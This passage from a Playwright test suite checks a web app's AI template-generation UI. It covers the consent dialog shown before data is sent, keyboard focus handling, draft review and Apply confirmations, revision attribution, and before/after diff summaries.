    await expect(dialog.getByTestId('generation-disclosure-profiles')).toContainText('up to 4000 output tokens');
    await expect(dialog.getByTestId('generation-disclosure-rule')).toContainText('never further user or entity data');
    expect(sent).toHaveLength(0);

    await dialog.getByRole('button', { name: 'Send to api.deepseek.com' }).click();
    await expect(page.getByTestId('generate-review-CustomHeader')).toBeVisible();
    expect(sent).toHaveLength(1);
    expect(sent[0].groundingHash).toBe('stub-hash');
  });

  test('Cancel and Escape send nothing and return focus to Generate', async ({ page }) => {
    const sent = await spyGenerate(page, okDraft);
    await page.goto('/category/new');
    await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
    const generate = page.getByTestId('generate-button-CustomHeader');

    await generate.click();
    await page.getByTestId('generation-disclosure-cancel').click();
    await expect(page.getByTestId('generation-disclosure')).toHaveCount(0);
    await expect(generate).toBeFocused();

    await generate.click();
    await expect(page.getByTestId('generation-disclosure')).toBeVisible();
    await page.keyboard.press('Escape');
    await expect(page.getByTestId('generation-disclosure')).toHaveCount(0);
    await expect(generate).toBeFocused();
    await page.waitForTimeout(200);
    expect(sent).toHaveLength(0);
  });

  test('a long disclosure at 375px keeps its actions reachable and scrolls by keyboard', async ({ page }) => {
    await page.setViewportSize({ width: 375, height: 667 });
    const long = { call: 0, role: 'user', key: 'samples', label: 'Sample values', bytes: 10240, text: Array.from({ length: 400 }, (_, i) => `line ${i} of a long sample`).join('\n'), constant: false };
    await spyGenerate(page, okDraft, undefined, [...stubDisclosure.sections, long]);
    await page.goto('/category/new');
    await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
    await page.getByTestId('generate-button-CustomHeader').click();

    const send = page.getByTestId('generation-disclosure-send');
    await expect(send).toBeInViewport();
    await expect(page.getByTestId('generation-disclosure-cancel')).toBeInViewport();
    const list = page.getByTestId('generation-disclosure-sections');
    // The trap starts on Cancel; past Send it wraps to the list, the first stop.
    await expect(page.getByTestId('generation-disclosure-cancel')).toBeFocused();
    await tabUntilFocused(page, list);
    const before = await list.evaluate((el) => el.scrollTop);
    await page.keyboard.press('PageDown');
    await page.keyboard.press('PageDown');
    await expect.poll(() => list.evaluate((el) => el.scrollTop)).toBeGreaterThan(before);
    await expect(send).toBeInViewport();
  });

  test('after Send focus waits on the status region, then returns to Generate', async ({ page }) => {
    let release!: () => void;
    const gate = new Promise<void>((resolve) => { release = resolve; });
    await spyGenerate(page, okDraft, gate);
    await page.goto('/category/new');
    await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
    await page.getByTestId('generate-button-CustomHeader').click();
    await sendDisclosure(page);

    const status = page.getByTestId('generate-status-CustomHeader');
    await expect(status).toBeFocused();
    await expect(page.getByTestId('generate-button-CustomHeader')).toBeDisabled();
    release();
    await expect(page.getByTestId('generate-button-CustomHeader')).toBeFocused();
  });

  for (const [name, failure] of Object.entries({
    'an HTTP error': (route: Route) => route.fulfill({ status: 502, contentType: 'application/json', body: JSON.stringify({ error: 'template generation provider error' }) }),
    'a network rejection': (route: Route) => route.abort(),
  })) {
    test(`after ${name} focus is on Generate, not body`, async ({ page }) => {
      await page.route('**/v1/category/generateTemplate', async (route) => {
        if (route.request().postDataJSON()?.dryRun) {
          await route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify(stubDisclosure) });
          return;
        }
        await failure(route);
      });
      await page.goto('/category/new');
      await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
      await page.getByTestId('generate-button-CustomHeader').click();
      await sendDisclosure(page);
      await expect(page.getByTestId('generate-error-CustomHeader')).toBeVisible();
      await expect(page.getByTestId('generate-button-CustomHeader')).toBeFocused();
    });
  }

  test('a 409 shows Review again and opens nothing by itself', async ({ page }) => {
    await spyGenerate(page, () => ({ status: 409, body: { error: 'the data to be sent changed; review it again' } }));
    await page.goto('/category/new');
    await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
    await page.getByTestId('generate-button-CustomHeader').click();
    await sendDisclosure(page);
    await expect(page.getByTestId('generate-status-CustomHeader')).toHaveText('The data to be sent changed.');
    await expect(page.getByTestId('generate-review-again-CustomHeader')).toBeVisible();
    await page.waitForTimeout(300);
    await expect(page.getByTestId('generation-disclosure')).toHaveCount(0);

    await page.getByTestId('generate-review-again-CustomHeader').click();
    await expect(page.getByTestId('generation-disclosure')).toBeVisible();
  });

  test('a 409 arriving while search is open leaves only search open, and Review again is refused over it', async ({ page }) => {
    let release!: () => void;
    const gate = new Promise<void>((resolve) => { release = resolve; });
    await spyGenerate(page, () => ({ status: 409, body: { error: 'the data to be sent changed; review it again' } }), gate);
    await page.goto('/category/new');
    await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
    await page.getByTestId('generate-button-CustomHeader').click();
    await sendDisclosure(page);

    await page.keyboard.press('ControlOrMeta+k');
    const search = page.getByRole('dialog', { name: 'Search' });
    await expect(search).toBeVisible();
    release();
    await expect(page.getByTestId('generate-status-CustomHeader')).toHaveText('The data to be sent changed.');
    await expect(page.getByTestId('generation-disclosure')).toHaveCount(0);
    const input = search.getByRole('combobox', { name: 'Search' });
    await input.fill('abc');
    await expect(input).toHaveValue('abc');

    // The page behind search is inert, so press Review again from script.
    await page.getByTestId('generate-review-again-CustomHeader').evaluate((el: HTMLElement) => el.click());
    await expect(search.getByRole('status')).toHaveText('Close this dialog first to review what template generation will send.');
    await expect(page.getByTestId('generation-disclosure')).toHaveCount(0);
    await expect(search).toBeVisible();
  });

  test('the whole-template panel opens the disclosure too, and focus returns to its Generate', async ({ page }) => {
    const sent: unknown[] = [];
    await page.route('**/v1/category/generateTemplate', async (route) => {
      const body = route.request().postDataJSON();
      if (body?.dryRun) {
        await route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify(stubDisclosure) });
        return;
      }
      sent.push(body);
      await route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ target: 'bundle', valid: true, explanation: 'x', slots: { CustomCSS: '.a{}' } }) });
    });
    await page.goto('/category/new');
    await page.getByTestId('template-bundle-generate-prompt').fill('a template');
    const generate = page.getByTestId('template-bundle-generate-button');
    await generate.click();
    await page.getByTestId('generation-disclosure-cancel').click();
    await expect(generate).toBeFocused();
    expect(sent).toHaveLength(0);

    await generate.click();
    await sendDisclosure(page);
    await expect(page.getByTestId('template-bundle-review')).toBeVisible();
    await expect(generate).toBeFocused();
    expect(sent).toHaveLength(1);
  });
});

// The review panel is removed by Apply and Discard, which hold focus; the draft
// text is long and capped, so it must be reachable and scrollable by keyboard.
test.describe('Draft review panels and the keyboard', () => {
  const pairReply = { target: 'bundle', valid: true, explanation: 'x', slots: { CustomHeader: '<h1>Draft</h1>', CustomHeaderCSS: '.d{}' } };
  const bundleReply = { target: 'bundle', valid: true, explanation: 'x', slots: { CustomHeader: '<h1>Draft</h1>', CustomHeaderCSS: '' } };
  async function stub(page: Page, reply: unknown) {
    await page.route('**/v1/category/generateTemplate', withDisclosure(async (route) => {
      await route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify(reply) });
    }));
  }

  for (const action of ['apply', 'discard']) {
    test(`${action} on a pair draft returns focus to Generate`, async ({ page }) => {
      await stub(page, pairReply);
      await page.goto('/category/new');
      await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
      await page.getByTestId('generate-button-CustomHeader').click();
      await sendDisclosure(page);
      await page.getByTestId(`generate-${action}-CustomHeader`).click();
      await expect(page.getByTestId('generate-review-CustomHeader')).toHaveCount(0);
      await expect(page.getByTestId('generate-button-CustomHeader')).toBeFocused();
    });

    test(`${action} on a whole-template draft returns focus to Generate`, async ({ page }) => {
      await stub(page, bundleReply);
      await page.goto('/category/new');
      await page.getByTestId('template-bundle-generate-prompt').fill('a template');
      await page.getByTestId('template-bundle-generate-button').click();
      await sendDisclosure(page);
      await page.getByTestId(`template-bundle-${action}`).click();
      await expect(page.getByTestId('template-bundle-review')).toHaveCount(0);
      await expect(page.getByTestId('template-bundle-generate-button')).toBeFocused();
    });
  }

  test('Tab reaches the pair draft text, a named scrollable region', async ({ page }) => {
    const long = { ...pairReply, slots: { CustomHeader: Array.from({ length: 80 }, (_, i) => `<p>line ${i}</p>`).join('\n'), CustomHeaderCSS: '.d{}' } };
    await stub(page, long);
    await page.goto('/category/new');
    await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
    await page.getByTestId('generate-button-CustomHeader').click();
    await sendDisclosure(page);
    await expect(page.getByTestId('generate-status-CustomHeader')).toContainText('ready');
    await expect(page.getByTestId('generate-button-CustomHeader')).toBeFocused();
    const text = page.getByRole('region', { name: 'Draft text of CustomHeader', exact: true });
    await tabUntilFocused(page, text);
    await page.keyboard.press('PageDown');
    await expect.poll(() => text.evaluate((el) => el.scrollTop)).toBeGreaterThan(0);
  });

  test('Tab reaches the whole-template draft text, a named scrollable region', async ({ page }) => {
    await stub(page, bundleReply);
    await page.goto('/category/new');
    await page.getByTestId('template-bundle-generate-prompt').fill('a template');
    await page.getByTestId('template-bundle-generate-button').click();
    await sendDisclosure(page);
    await expect(page.getByTestId('template-bundle-generate-button')).toBeFocused();
    // The code is behind a closed "Show code" disclosure; the keyboard opens it.
    const showCode = page.getByTestId('template-bundle-show-code-CustomHeader');
    await tabUntilFocused(page, showCode.locator('> summary'), 12);
    await page.keyboard.press('Enter');
    await expect(showCode).toHaveJSProperty('open', true);
    await tabUntilFocused(page, page.getByRole('region', { name: 'Draft text of CustomHeader', exact: true }));
  });

  test('answering the disclosure at once leaves no focus trap behind', async ({ page }) => {
    await stub(page, bundleReply);
    await page.goto('/category/new');
    await page.getByTestId('template-bundle-generate-prompt').fill('a template');
    // Send in the same task the dialog opens in, before x-trap arms (15ms).
    await page.evaluate(async () => {
      const store = (window as any).Alpine.store('generationDisclosure');
      (document.querySelector('[data-testid="template-bundle-generate-button"]') as HTMLButtonElement).click();
      while (!store.isOpen) await new Promise((r) => setTimeout(r, 0));
      store.send();
    });
    await expect(page.getByTestId('template-bundle-review')).toBeVisible();
    await expect(page.getByTestId('generation-disclosure')).toHaveCount(0);
    await page.waitForTimeout(100);
    await page.getByTestId('template-bundle-generate-button').focus();
    // The listener is installed before the key is pressed (an un-awaited evaluate could lose the race).
    await page.evaluate(() => {
      document.addEventListener('keydown', (e) => setTimeout(() => { (window as any).__tabPrevented = e.defaultPrevented; }, 0), { once: true });
    });
    await page.keyboard.press('Tab');
    await expect.poll(() => page.evaluate(() => (window as any).__tabPrevented)).toBe(false);
  });

  test('focus stays in the disclosure: Tab and Shift+Tab wrap, and the page behind is inert', async ({ page }) => {
    await stub(page, bundleReply);
    await page.goto('/category/new');
    await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
    await page.getByTestId('generate-button-CustomHeader').click();
    const dialog = page.getByTestId('generation-disclosure');
    await expect(page.getByTestId('generation-disclosure-cancel')).toBeFocused();
    const inside = () => page.evaluate(() => !!document.activeElement?.closest('[data-testid="generation-disclosure"]'));
    // Focus has to move to a specific stop, not merely stay inside.
    const cancel = page.getByTestId('generation-disclosure-cancel');
    const send = page.getByTestId('generation-disclosure-send');
    const list = page.getByTestId('generation-disclosure-sections');
    await page.keyboard.press('Tab');
    await expect(send).toBeFocused();
    await page.keyboard.press('Tab');
    await expect(list).toBeFocused();
    await page.keyboard.press('Shift+Tab');
    await expect(send).toBeFocused();
    await page.keyboard.press('Shift+Tab');
    await expect(cancel).toBeFocused();
    for (const key of ['Tab', 'Tab', 'Tab', 'Tab', 'Tab', 'Shift+Tab', 'Shift+Tab', 'Shift+Tab', 'Shift+Tab', 'Shift+Tab', 'Shift+Tab']) {
      await page.keyboard.press(key);
      expect(await inside(), `after ${key}`).toBe(true);
    }
    await expect(dialog).toBeVisible();
    expect(await page.getByTestId('generate-button-CustomHeader').evaluate((el) => !!el.closest('[inert]'))).toBe(true);
  });

  test('after a mouse click on the heading or the backdrop, Tab and Shift+Tab stay in the disclosure', async ({ page }) => {
    await stub(page, bundleReply);
    await page.goto('/category/new');
    await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
    await page.getByTestId('generate-button-CustomHeader').click();
    await expect(page.getByTestId('generation-disclosure-cancel')).toBeFocused();
    const inside = () => page.evaluate(() => !!document.activeElement?.closest('[data-testid="generation-disclosure"]'));
    const heading = page.getByRole('heading', { name: 'Review what will be sent' });
    for (const [click, key] of [['heading', 'Shift+Tab'], ['heading', 'Tab'], ['backdrop', 'Shift+Tab'], ['backdrop', 'Tab']] as const) {
      if (click === 'heading') await heading.click();
      else await page.mouse.click(3, 3);
      await page.keyboard.press(key);
      expect(await inside(), `${key} after a click on the ${click}`).toBe(true);
    }
    // A click on the backdrop never dismisses it.
    await expect(page.getByTestId('generation-disclosure')).toBeVisible();
  });

  for (const how of ['disabled', 'removed']) {
    test(`Cancel with Generate ${how} falls back to the prompt`, async ({ page }) => {
      await stub(page, bundleReply);
      await page.goto('/category/new');
      await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
      await page.getByTestId('generate-button-CustomHeader').click();
      await expect(page.getByTestId('generation-disclosure')).toBeVisible();
      await page.getByTestId('generate-button-CustomHeader').evaluate((el, mode) => {
        if (mode === 'disabled') (el as HTMLButtonElement).disabled = true;
        else el.remove();
      }, how);
      await page.getByTestId('generation-disclosure-cancel').click();
      await expect(page.getByTestId('generation-disclosure')).toHaveCount(0);
      // The status region is empty (and so not painted) after Cancel; the prompt is next.
      await expect(page.getByTestId('generate-prompt-CustomHeader')).toBeFocused();
    });

    test(`Apply with the whole-template Generate ${how} falls back to the status region`, async ({ page }) => {
      await stub(page, bundleReply);
      await page.goto('/category/new');
      await page.getByTestId('template-bundle-generate-prompt').fill('a template');
      await page.getByTestId('template-bundle-generate-button').click();
      await sendDisclosure(page);
      await page.getByTestId('template-bundle-generate-button').evaluate((el, mode) => {
        if (mode === 'disabled') (el as HTMLButtonElement).disabled = true;
        else el.remove();
      }, how);
      await page.getByTestId('template-bundle-apply').click();
      await expect(page.getByTestId('template-bundle-review')).toHaveCount(0);
      // Apply leaves a status message, so the status region is painted and takes focus.
      await expect(page.getByTestId('template-bundle-status')).toBeFocused();
    });
  }
});


// Phase 4: a whole template is planned and then written section by section. The
// picker chooses the sections; a section that could not be generated is named;
// Apply asks one question about the fields it would change.
test.describe('Whole-template sections, failed slots and Apply', () => {
  const carriers = [
    { path: '/category/new', carrier: 'category', own: 'CustomOwnEntities', other: 'CustomPreview' },
    { path: '/resourceCategory/new', carrier: 'resourceCategory', own: 'CustomPreview', other: 'CustomOwnEntities' },
    { path: '/noteType/new', carrier: 'noteType', own: 'CustomHeader', other: 'CustomPreview' },
  ];

  for (const { path, carrier, own, other } of carriers) {
    test(`${carrier}: the picker offers this carrier's sections and sends the ticked ones`, async ({ page }) => {
      const bodies: Record<string, unknown>[] = [];
      await page.route(`**/v1/${carrier}/generateTemplate`, withDisclosure(async (route) => {
        bodies.push(route.request().postDataJSON());
        await route.fulfill({
          status: 200,
          contentType: 'application/json',
          body: JSON.stringify({ target: 'bundle', valid: true, explanation: 'x', slots: { CustomHeader: '<h1>x</h1>', CustomHeaderCSS: '' } }),
        });
      }));
      await page.goto(path);
      // The section picker is a disclosure under the generator, closed on load.
      const picker = page.getByTestId('template-bundle-sections');
      await expect(picker).toHaveJSProperty('open', false);
      await expect(picker.locator('> summary')).toContainText('Generator chooses');
      await picker.locator('> summary').click();
      const header = page.getByTestId('template-bundle-section-CustomHeader');
      await expect(header).toBeVisible({ timeout: 10000 });
      await expect(page.getByTestId(`template-bundle-section-${own}`)).toBeVisible();
      await expect(page.getByTestId(`template-bundle-section-${other}`)).toHaveCount(0);
      // A companion is not a section of its own.
      await expect(page.getByTestId('template-bundle-section-CustomHeaderCSS')).toHaveCount(0);

      // Labelled and grouped for assistive technology.
      const group = page.getByRole('group', { name: /Sections to generate/ });
      await expect(group).toBeVisible();
      await expect(group.getByRole('checkbox', { name: 'Header', exact: true })).toBeVisible();
      await expect(group.getByRole('checkbox', { name: /Shared CSS/ })).toBeVisible();

      // None ticked: the generator chooses, so no slots field.
      await page.getByTestId('template-bundle-generate-prompt').fill('a card');
      await page.getByTestId('template-bundle-generate-button').click();
      await sendDisclosure(page);
      await expect(page.getByTestId('template-bundle-review')).toBeVisible({ timeout: 10000 });
      expect(bodies.at(-1)).not.toHaveProperty('slots');
      await page.getByTestId('template-bundle-discard').click();

      // Ticked: exactly those are sent.
      await header.check();
      await page.getByTestId(`template-bundle-section-${own}`).check();
      await page.getByTestId('template-bundle-section-CustomCSS').check();
      await page.getByTestId('template-bundle-generate-button').click();
      await sendDisclosure(page);
      await expect(page.getByTestId('template-bundle-review')).toBeVisible({ timeout: 10000 });
      const expected = [...new Set(['CustomHeader', own, 'CustomCSS'])];
      expect((bodies.at(-1) as { slots: string[] }).slots.sort()).toEqual(expected.sort());
    });
  }

  test('the status line says it can take up to a minute while sections are written', async ({ page }) => {
    let release!: () => void;
    const released = new Promise<void>((resolve) => { release = resolve; });
    await page.route('**/v1/category/generateTemplate', withDisclosure(async (route) => {
      await released;
      await route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ target: 'bundle', valid: true, explanation: 'x', slots: { CustomHeader: '<h1>x</h1>', CustomHeaderCSS: '' } }) });
    }));
    await page.goto('/category/new');
    await page.getByTestId('template-bundle-generate-prompt').fill('a card');
    await page.getByTestId('template-bundle-generate-button').click();
    await sendDisclosure(page);
    await expect(page.getByTestId('template-bundle-status')).toContainText('up to a minute');
    release();
    await expect(page.getByTestId('template-bundle-review')).toBeVisible({ timeout: 10000 });
  });

  test('failed slots are named beside the draft and the rest can be applied', async ({ page }) => {
    await page.route('**/v1/category/generateTemplate', withDisclosure(async (route) => {
      await route.fulfill({
        status: 200,
        contentType: 'application/json',
        body: JSON.stringify({
          target: 'bundle', valid: true, explanation: 'x',
          slots: { CustomHeader: '<h1>Card</h1>', CustomHeaderCSS: '.card{}' },
          failedSlots: ['CustomSidebar'],
          issues: [{ severity: 'warning', message: 'CustomSidebar could not be generated and was left unchanged: the request ran out of time' }],
        }),
      });
    }));
    await page.goto('/category/new');
    await page.getByTestId('template-bundle-generate-prompt').fill('a card');
    await page.getByTestId('template-bundle-generate-button').click();
    await sendDisclosure(page);
    const review = page.getByTestId('template-bundle-review');
    await expect(review).toBeVisible({ timeout: 10000 });
    await expect(review.getByTestId('template-bundle-failed-slots')).toContainText('CustomSidebar');
    await expect(page.getByTestId('template-bundle-status')).toContainText('CustomSidebar');
    // Not repeated as a red issue, and not listed as a returned slot.
    await expect(review.getByTestId('template-bundle-review-issues')).toBeHidden();
    await expect(review.getByTestId('template-bundle-review-slot-CustomSidebar')).toHaveCount(0);
    await page.getByTestId('template-bundle-apply').click();
    await expect(page.locator('input[name="CustomHeader"]')).toHaveValue('<h1>Card</h1>');
    await expect(page.locator('input[name="CustomSidebar"]')).toHaveValue('');
  });

  const headerOnly = { target: 'bundle', valid: true, explanation: 'x', slots: { CustomHeader: '<h1>Draft</h1>', CustomHeaderCSS: '.draft{}' } };

  async function typeInto(page: Page, label: string, text: string) {
    const editor = page.locator(`.cm-content[aria-label="${label}"]`);
    await expect(editor).toBeVisible({ timeout: 10000 });
    await editor.click();
    await page.keyboard.type(text);
  }

  test('Apply asks once, names only the returned fields that hold something, and Cancel changes nothing', async ({ page }) => {
    await page.route('**/v1/category/generateTemplate', withDisclosure(async (route) => {
      await route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify(headerOnly) });
    }));
    await page.goto('/category/new');
    await typeInto(page, 'Custom Header', '<p>mine</p>');
    await typeInto(page, 'Custom Sidebar', '<p>not touched</p>');
    await page.getByTestId('template-bundle-generate-prompt').fill('a header');
    await page.getByTestId('template-bundle-generate-button').click();
    await sendDisclosure(page);
    await expect(page.getByTestId('template-bundle-review')).toBeVisible({ timeout: 10000 });

    await page.getByTestId('template-bundle-apply').click();
    const dialog = page.getByRole('alertdialog', { name: 'Replace your content?' });
    await expect(dialog).toBeVisible();
    await expect(dialog).toContainText('CustomHeader');
    // The empty companion is not replaced; untouched fields are not mentioned.
    await expect(dialog).not.toContainText('CustomHeaderCSS');
    await expect(dialog).not.toContainText('CustomSidebar');
    await expect(dialog).not.toContainText('MetaSchema');
    await expect(dialog).not.toContainText('edited since');
    await dialog.getByRole('button', { name: 'Keep my content' }).click();
    await expect(page.locator('input[name="CustomHeader"]')).toHaveValue('<p>mine</p>');
    await expect(page.locator('input[name="CustomHeaderCSS"]')).toHaveValue('');
    await expect(page.getByTestId('template-bundle-apply')).toBeFocused();

    await page.getByTestId('template-bundle-apply').click();
    await page.getByRole('alertdialog', { name: 'Replace your content?' }).getByRole('button', { name: 'Replace' }).click();
    await expect(page.locator('input[name="CustomHeader"]')).toHaveValue('<h1>Draft</h1>');
    await expect(page.locator('input[name="CustomHeaderCSS"]')).toHaveValue('.draft{}');
    await expect(page.locator('input[name="CustomSidebar"]')).toHaveValue('<p>not touched</p>');
  });

  test('a returned field the user cleared while the request ran still makes Apply ask, and is marked', async ({ page }) => {
    let release!: () => void;
    const released = new Promise<void>((resolve) => { release = resolve; });
    await page.route('**/v1/category/generateTemplate', withDisclosure(async (route) => {
      await released;
      await route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify(headerOnly) });
    }));
    await page.goto('/category/new');
    await typeInto(page, 'Custom Header', '<p>mine</p>');
    await page.getByTestId('template-bundle-generate-prompt').fill('a header');
    await page.getByTestId('template-bundle-generate-button').click();
    await sendDisclosure(page);
    // Clear the authored header while the request runs.
    const editor = page.locator('.cm-content[aria-label="Custom Header"]');
    await editor.click();
    await page.keyboard.press('ControlOrMeta+a');
    await page.keyboard.press('Delete');
    await expect(page.locator('input[name="CustomHeader"]')).toHaveValue('');
    release();

    await expect(page.getByTestId('template-bundle-review')).toBeVisible({ timeout: 10000 });
    await page.getByTestId('template-bundle-apply').click();
    const dialog = page.getByRole('alertdialog', { name: 'Replace your content?' });
    await expect(dialog).toContainText('CustomHeader');
    await expect(dialog).toContainText('edited since');
    await dialog.getByRole('button', { name: 'Keep my content' }).click();
    await expect(page.locator('input[name="CustomHeader"]')).toHaveValue('');
    await expect(page.getByTestId('template-bundle-apply')).toBeFocused();
  });
});

// Every successful Apply, from any generate surface, is attributed on the save
// the form posts: the revision records `generated` in its applied list.
test.describe('Generated content is attributed on the saved revision', () => {
  const surfaces = [
    {
      name: 'a per-slot pair',
      field: 'CustomHeader',
      reply: { target: 'bundle', valid: true, slots: { CustomHeader: '<h1>G</h1>', CustomHeaderCSS: 'h1{color:red}' } },
      input: 'CustomHeader',
      expected: '<h1>G</h1>',
    },
    {
      name: 'the shared CustomCSS',
      field: 'CustomCSS',
      reply: { target: 'slot', valid: true, content: '.g{color:red}' },
      input: 'CustomCSS',
      expected: '.g{color:red}',
    },
    {
      name: 'the MetaSchema',
      field: 'MetaSchema',
      reply: { target: 'metaschema', valid: true, content: '{"type":"object","properties":{"a":{"type":"string"}}}' },
      input: 'MetaSchema',
      expected: '{"type":"object","properties":{"a":{"type":"string"}}}',
    },
  ];

  for (const surface of surfaces) {
    test(`${surface.name} records generated`, async ({ page, apiClient }) => {
      const cat = await apiClient.createCategory(`Generated ${surface.field} ${Date.now()}`);
      await page.route('**/v1/category/generateTemplate', withDisclosure(async (route) => {
        await route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify(surface.reply) });
      }));
      await page.goto(`/category/edit?id=${cat.ID}`);
      await page.getByTestId(`generate-prompt-${surface.field}`).fill('something');
      await page.getByTestId(`generate-button-${surface.field}`).click();
      await sendDisclosure(page);
      await page.getByTestId(`generate-apply-${surface.field}`).click();
      await expect(page.locator(`input[name="${surface.input}"]`)).toHaveValue(surface.expected);
      await expect(page.locator('input[name="revisionApplied"][value="generated"]')).toHaveCount(1);

      await page.locator('#template-editor-form').getByRole('button', { name: 'Save', exact: true }).click();
      await page.waitForURL(/\/category\?id=/);
      const revisions = await (await page.request.get(`/v1/category/revisions?id=${cat.ID}`)).json();
      expect(revisions[0]).toMatchObject({ source: 'form', applied: ['generated'] });
    });
  }

  test('the whole-template panel records generated', async ({ page, apiClient }) => {
    const cat = await apiClient.createCategory(`Generated bundle ${Date.now()}`);
    await page.route('**/v1/category/generateTemplate', withDisclosure(async (route) => {
      await route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({
        target: 'bundle', valid: true, slots: { CustomHeader: '<h1>B</h1>', CustomHeaderCSS: '' },
      }) });
    }));
    await page.goto(`/category/edit?id=${cat.ID}`);
    await page.getByTestId('template-bundle-generate-prompt').fill('a card');
    await page.getByTestId('template-bundle-generate-button').click();
    await sendDisclosure(page);
    await page.getByTestId('template-bundle-apply').click();
    await expect(page.locator('input[name="revisionApplied"][value="generated"]')).toHaveCount(1);
    await page.locator('#template-editor-form').getByRole('button', { name: 'Save', exact: true }).click();
    await page.waitForURL(/\/category\?id=/);
    const revisions = await (await page.request.get(`/v1/category/revisions?id=${cat.ID}`)).json();
    expect(revisions[0]).toMatchObject({ source: 'form', applied: ['generated'] });
  });
});

// A draft is compared with the fields as they stood when Generate was pressed,
// so the reader sees what Apply changes before pressing it; and a run that ends
// out of sight says so.
test.describe('Draft before/after summary and the end of a run', () => {
  test('a pair draft lists what Apply changes per field, with the changed lines', async ({ page }) => {
    await page.route('**/v1/category/generateTemplate', withDisclosure(async (route) => {
      await route.fulfill({
        status: 200,
        contentType: 'application/json',
        body: JSON.stringify({ target: 'bundle', valid: true, explanation: 'x', slots: { CustomHeader: '<h1>New</h1>\n<p>keep</p>', CustomHeaderCSS: 'h1{color:red}' } }),
      });
    }));
    await page.goto('/category/new');
    const header = page.locator('.cm-content[aria-label="Custom Header"]');
    await expect(header).toBeVisible({ timeout: 10000 });
    await header.click();
    await page.keyboard.insertText('<h1>Old</h1>\n<p>keep</p>');
    await expect(page.locator('input[name="CustomHeader"]')).toHaveValue('<h1>Old</h1>\n<p>keep</p>');

    await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
    await page.getByTestId('generate-button-CustomHeader').click();
    await sendDisclosure(page);

    const review = page.getByTestId('generate-review-CustomHeader');
    await expect(review).toHaveAttribute('data-outcome', 'ready', { timeout: 10000 });
    await expect(page.locator('#CustomHeader-genreview')).toHaveText('Draft ready');
    const summary = page.getByTestId('generate-summary-CustomHeader');
    await expect(summary.getByTestId('generate-summary-row-CustomHeader')).toContainText('Changed: +1 / -1 lines (2 to 2)');
    await expect(summary.getByTestId('generate-summary-row-CustomHeaderCSS')).toContainText('New: 1 line');

    const diff = page.getByTestId('generate-diff-CustomHeader');
    await diff.locator('summary').click();
    await expect(diff.getByTestId('diff-row-del')).toHaveText(['- <h1>Old</h1>']);
    await expect(diff.getByTestId('diff-row-add')).toHaveText(['+ <h1>New</h1>']);
    await expect(diff.getByTestId('diff-row-same')).toHaveText(['  <p>keep</p>']);
    // A new field has no "before", so it offers no line view: its draft text is the whole change.
    await expect(page.getByTestId('generate-diff-CustomHeaderCSS')).toHaveCount(0);
  });

  test('a draft with issues is marked as needing review', async ({ page }) => {
    await page.route('**/v1/category/generateTemplate', withDisclosure(async (route) => {
      await route.fulfill({
        status: 200,
        contentType: 'application/json',
        body: JSON.stringify({ target: 'bundle', valid: false, issues: [{ severity: 'error', message: 'Unknown shortcode [nope].' }], slots: { CustomHeader: '[nope]', CustomHeaderCSS: '' } }),
      });
    }));
    await page.goto('/category/new');
    await expect(page.getByTestId('generate-button-CustomHeader')).toBeVisible({ timeout: 10000 });
    await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
    await page.getByTestId('generate-button-CustomHeader').click();
    await sendDisclosure(page);
    const review = page.getByTestId('generate-review-CustomHeader');
    await expect(review).toHaveAttribute('data-outcome', 'review', { timeout: 10000 });
    await expect(page.locator('#CustomHeader-genreview')).toHaveText('Draft needs review');
  });

  test('a whole-template draft summarises every section it writes', async ({ page }) => {
    await page.route('**/v1/category/generateTemplate', withDisclosure(async (route) => {
      await route.fulfill({
        status: 200,
        contentType: 'application/json',
        body: JSON.stringify({ target: 'bundle', valid: true, explanation: 'A card.', slots: { CustomHeader: '<h1>Card</h1>', CustomHeaderCSS: '', CustomCSS: '.card{padding:1rem}' } }),
      });
    }));
    await page.goto('/category/new');
    await expect(page.getByTestId('template-bundle-generate-button')).toBeVisible({ timeout: 10000 });
    await page.getByTestId('template-bundle-generate-prompt').fill('a card');
    await page.getByTestId('template-bundle-generate-button').click();
    await sendDisclosure(page);

    const review = page.getByTestId('template-bundle-review');
    await expect(review).toHaveAttribute('data-outcome', 'ready', { timeout: 10000 });
    const summary = page.getByTestId('template-bundle-summary');
    await expect(summary).toContainText('2 slots change, 1 unchanged');
    await expect(page.getByTestId('template-bundle-summary-row-CustomHeader')).toContainText('New: 1 line');
    await expect(page.getByTestId('template-bundle-summary-row-CustomHeaderCSS')).toContainText('No change');
    await expect(page.getByTestId('template-bundle-summary-row-CustomCSS')).toContainText('New: 1 line');
  });

  test('a run that ends out of sight shows a notice that leads to the draft', async ({ page }) => {
    let release!: () => void;
    const released = new Promise<void>((resolve) => { release = resolve; });
    await page.route('**/v1/category/generateTemplate', withDisclosure(async (route) => {
      await released;
      await route.fulfill({
        status: 200,
        contentType: 'application/json',
        body: JSON.stringify({ target: 'bundle', valid: true, explanation: 'x', slots: { CustomHeader: '<h1>Draft</h1>', CustomHeaderCSS: '' } }),
      });
    }));
    await page.goto('/category/new');
    await expect(page.getByTestId('generate-button-CustomHeader')).toBeVisible({ timeout: 10000 });
    await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
    await page.getByTestId('generate-button-CustomHeader').click();
    await sendDisclosure(page);
    // The reader scrolls elsewhere while the run works.
    await page.evaluate(() => window.scrollTo(0, 0));
    await page.locator('input[name="name"]').focus();
    release();

    const notice = page.getByTestId('generation-end-notice');
    await expect(notice).toBeVisible({ timeout: 10000 });
